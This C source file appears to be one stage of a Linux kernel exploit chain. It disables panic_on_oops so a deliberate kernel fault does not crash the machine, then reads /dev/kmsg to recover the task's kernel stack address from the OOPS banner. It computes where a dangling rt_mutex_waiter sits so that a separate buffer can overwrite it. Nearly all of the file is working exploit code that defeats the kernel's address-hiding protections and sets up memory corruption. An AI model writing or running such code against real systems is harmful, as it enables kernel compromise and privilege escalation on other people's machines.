/* Leak this task's kernel stack address from the kernel's own OOPS output.
 *
 * The read oracle (kread) proves the kernel dereferences waiter->lock.  When the
 * walk faults, the OOPS banner prints, among other things:
 *
 *     Process <comm> (pid: N, stack limit = 0xffffffc4f76f0000)
 *     task: ffffffc4f79f0000 task.stack: ffffffc4f76f0000
 *     sp : ffffffc4f76f3c60
 *
 * task.stack is exactly the value the spec calls unreachable: /proc/<tid>/stack
 * is EPERM, stat's kstkesp is 0, /proc/<tid>/syscall is EPERM -- but the kernel
 * prints it to its own log, and /dev/kmsg makes that log readable to root.
 *
 * Combined with panic_on_oops=0 the kernel keeps running, so the address is
 * usable within the same boot: the dangling rt_mutex_waiter for a task sits at
 * stack + 0x3bf0, and the 1288-byte carrier buffer can rewrite it.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

static int wr_file(const char *path, const char *val)
{
    int fd = open(path, O_WRONLY);
    if (fd < 0) return -1;
    ssize_t n = write(fd, val, strlen(val));
    close(fd);
    return n < 0 ? -1 : 0;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[sl] uid=%d\n", getuid());

    /* Make the upcoming fault survivable. */
    if (wr_file("/proc/sys/kernel/panic_on_oops", "0\n") < 0)
        printf("[sl] cannot disable panic_on_oops: %s\n", strerror(errno));
    else
        printf("[sl] panic_on_oops=0\n");

    /* Drain whatever is already buffered so we only see fresh lines. */
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) { printf("[sl] /dev/kmsg: %s\n", strerror(errno)); return 1; }
    char buf[8192];
    int drained = 0;
    while (read(fd, buf, sizeof buf - 1) > 0) drained++;
    printf("[sl] drained %d buffered records\n", drained);

    /* Report our own kernel stack from the log of a deliberate fault.
     * The fault itself is produced by the caller (kread), so here we just show
     * that the parser works on an already-present line. */
    int found = 0;
    for (int i = 0; i < 200000 && !found; i++) {
        ssize_t n = read(fd, buf, sizeof buf - 1);
        if (n <= 0) { if (errno == EAGAIN) { usleep(1000); continue; } break; }
        buf[n] = 0;
        char *p = strstr(buf, "task.stack:");
        if (p) {
            unsigned long long stack = strtoull(p + 11, NULL, 16);
            printf("[sl] FOUND task.stack = %#llx  (waiter at %#llx)\n",
                   stack, stack + 0x3bf0);
            found = 1;
        }
    }
    close(fd);
    printf("[sl] done found=%d\n", found);
    return found ? 0 : 1;
}
